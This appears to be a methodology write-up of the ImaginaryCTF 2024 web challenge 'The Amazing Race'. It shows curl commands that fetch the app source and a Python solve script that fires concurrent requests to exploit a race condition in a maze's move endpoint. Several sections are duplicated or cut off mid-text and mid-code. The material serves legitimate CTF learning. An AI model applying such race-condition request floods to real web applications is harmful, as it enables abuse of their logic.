# The Amazing Race

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0F930F776A3A245B`
> Repository: siunam321/CTF-Writeups
> Original path: ImaginaryCTF-2024/Web/The-Amazing-Race/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/ImaginaryCTF-2024/Web/The-Amazing-Race/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** ImaginaryCTF 2024
**Difficulty:** 

## Description

Solved by: @siunam 100 solves / 100 points Author: @puzzler7 Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Concept

Solved by: @siunam 100 solves / 100 points Author: @puzzler7 Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for The Amazing Race and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Exploitation

## Tools

curl, python, file, docker

## Phases

### enumeration: Enumeration

Index page: When we go to /, it redirects us to /. In here, we can play a maze game by clicking those "Up", "Down", "Left", and "Right" button. Let's click the "Right" button! When we click one of those buttons, it'll send a POST request to /move with GET parameter id= and move=. After playing with this game, we can learn that . is a walkable path, @ is our player current position, # is the walls, and F is the goal. If we take a closer look at the last 3 rows, we can see that the F is unreachabl

Documented artifact:
#.#
.@.
###
 ^
 |
 +-> not walkable

**Expected:** #.#.###.#...#..###.##...#..#...#..#
....#.#..###..#.....#.#..#..##..#.#
#.#....#....#.#.##.#...#.#.#...#.#F
...
┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/The-Amazing-Race)-[2024.07.22|15:25:19(HKT)]
└> curl http://the-amazing-race.chal.imaginaryctf.org/source -o app.py
[...]
...
from flask import Flask, redirect, render_template, Response, request
[...]
app = Flask(__name__)
[...]
@app.route("/maze")
def mazeSource():
    return Response(open("maze.py"), mimetype="text/plain")

@app.route("/docker")
def docker():
    return Response(open("Dockerfile"), mimetype="text/plain")
...
┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/The-Amazing-Race)-[2024.07.22|15:25:38(HKT)]
└> curl http://the-amazing-race.chal.imaginaryctf.org/maze -o maze.py        
[...]
┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/The-Amazing-Race)-[2024.07.22|15:28:27(HKT)]
└> curl http://the-amazing-race.chal.imaginaryctf.org/docker -o Dockerfile 
[...]
...
MAZE_SIZE = 35
[...]
@app.route("/", defaults={"mazeId": None})
@app.route("/")
def index(mazeId):
    [...]
    solved=getLoc(mazeId) == (MAZE_SIZE-1, MAZE_SIZE-1)
    return render_template("maze.html", 
        maze=getMaze(mazeId), 
        ma

### exploitation: Exploitation

Based on the above information, we can write a solve script to get the flag! Note: This solve script is far from perfect! We got the flag! Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
import requests
import aiohttp
import asyncio
import os
import re
from bs4 import BeautifulSoup

class Solver:
    MOVE_STEPS = 2

    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.MOVE_PLAYER_ENDPOINT = '/move'
        self.MAZE_SIZE = 35
        self.FLAG_FORMAT = re.compile('(ictf\{.*?\})')

    async def createNewMaze(self):
        mazeId = requests.get(self.baseUrl, allow_redirects=False).headers.get('Location').strip('/')
        return mazeId

    async def getMaze(self, mazeId):
        url = f'{self.baseUrl}/{mazeId}'
        responseText = requests.get(url).text
        maze = BeautifulSoup(responseText, 'html.parser').find('code').text.strip()
        maze2DList = [list(row) for row in maze.split('\n') if row]

        os.system('clear')
        print(f'[*] Maze ID: {mazeId} | Current maze:\n{maze}')
        return maze2DList

    async def moveToDirection(self, mazeId, direction):
        url = f'{self.baseUrl}{self.MOVE_PLAYER_ENDPOINT}'
        parameters = {
            'id': mazeId,
            'move': direction
        }

        requests.post(url, params=parameters)

        await self.getMaze(mazeId) # update console output

    async def asyncMoveToDirection(self, mazeId, direction):
        url = f'{self.baseUrl}{self.MOVE_PLAYER_ENDPOINT}?id={mazeId}&move={direction}'
        async with aiohttp.ClientSession() as session:
            async with session.post(url) as response:
                # the response is useless for us, so we'll just discard the response
                response.release()

    async def sendRaceConditionRequests(self, mazeId, direction, moveSteps=MOVE_STEPS):
        tasks = []
        for _ in range(moveSteps):
            task = asyncio.ensure_future(self.asyncMoveToDirection(mazeId, direction))
            tasks.append(task)

        await asyncio.gather(*tasks)

    async def getMazePlayerPosition(self, maze):
        playerPositions = list()
        for i in range(len(maze)):
            for j in range(len(maze[i])):
                if maze[i][j] == '@':
                    playerPositions.append((i, j))

        if len(playerPositions) == 1:
            return playerPositions[0]

        # sometimes the web app will write our player `@` in multiple places, 
        # so we'll only find the player who reaches the furthest
        return playerPositions[-1]

    async def performMazeAction(self, futureSteps, mazeId, direction, playerRow=0, playerColumn=0):
        # we don't want the player goes outside of the maze
        optimalMoveSteps = self.MOVE_STEPS
        if direction == 'right':
            optimalMoveSteps = self.MAZE_SIZE - playerRow + 1
            oppositeDirection = 'left'
        elif direction == 'down':
            optimalMoveSteps = self.MAZE_SIZE - playerColumn + 1
            oppositeDirection = 'up'

        # a wall is in front of us. Move to the opposite direction, 
        # then send 2 requests to the intended direction
        if '#' in futureSteps[-1]:
            await self.moveToDirection(mazeId, oppositeDirection)
            await self.sendRaceConditionRequests(mazeId, direction, moveSteps=optimalMoveSteps)
        elif '.' in futureSteps[-1] or 'F' in futureSteps[-1]:
            await self.moveToDirection(mazeId, direction)

    async def exploreMazeNeighbors(self, maze, direction, mazeId, playerRow=0, playerColumn=0):
        futureSteps = list()
        match direction:
            case 'right':
                futureSteps = maze[playerRow:playerRow + Solver.MOVE_STEPS]
                await self.performMazeAction(futureSteps, mazeId, direction, playerRow)
            case 'down':
                futureSteps = maze[playerColumn:playerColumn + Solver.MOVE_STEPS]
                await self.performMazeAction(futureSteps, mazeId, direction, playerColumn)

    async def getFlag(self, mazeId):
        url = f'{self.baseUrl}/{mazeId}'

        responseText = requests.get(url).text
        match = re.search(self.FLAG_FORMAT, responseText)
        if match is not None:
            flag = match.group(0)
            return flag
        
    async def solveMaze(self, mazeId):
        isSolved = False
        while not isSolved:
            maze = await self.getMaze(mazeId)

            playerColumn, playerRow = await self.getMazePlayerPosition(maze)
            isPlayerReachedTheGoal = True if playerRow == self.MAZE_SIZE - 1 and playerColumn == self.MAZE_SIZE - 1 else False
            if isPlayerReachedTheGoal:
                isSolved = True

            # we want to start from top left to top right, then continue from top right to bottom right
            isPlayerReachedAtTopRight = True if playerRow == self.MAZE_SIZE - 1 else False
            if not isPlayerReachedAtTopRight:
                mazeFirstRow = maze[0]
                direction = 'right'
                await self.exploreMazeNeighbors(mazeFirstRow, direction, mazeId, playerRow=playerRow)
            else:
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/ImaginaryCTF-2024/Web/The-Amazing-Race)-[2024.07.23|12:55:56(HKT)]
└> python3 solve.py
[*] Maze ID: 472d2492-37c8-4ae3-b490-e46a902eb567 | Current maze:
............@.......@##............
.#.#.#.........#.#....#...##....##.
#......#.##.##....#.#...#....#.#...
.#.#.#..#.....#.#..###.##.##.##.##.
.#.##..##.#.#..##.#.##...##.......@
.....#...#...##.......####.##.#.#..
#.#.####..#.##.##.#.#......#.#.#.#.
#.#..#..#.#......####.#.#.#........
...#...#.#.####.#.#..#..##..##.#.#.
.#.#.#........#....#.#.#..#..#.#...
..#.#..##.#.#..#.#....#..#..#.#.##.
.#..##..#.#..#.###.#.#.#.##........
...#.#.#...##.#...#.........#.##.#.
.#....#..#......#..#.##.#.#..#....@
#..##..#..##.##..##..#.#.#..#.#.#.#
.#..#.###..#...#...#...#..#....##..
...#.#.#..##.##.##.#.#...#..##.#.#@
.#...#..##......#.#...#.#..#.......
#..#...#..#.#.#...#.#..#..#.##.##..
##..#.##.##.#.#.#.#..#.#.#....##...
#..#.......#..#.#..#..#.#..#.#..#..
..#.#.##.#..##...#..#...##.##.#.#..
#.#.##..#.##..#.#..#.##.......

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `ImaginaryCTF-2024/Web/The-Amazing-Race/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/ImaginaryCTF-2024/Web/The-Amazing-Race/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
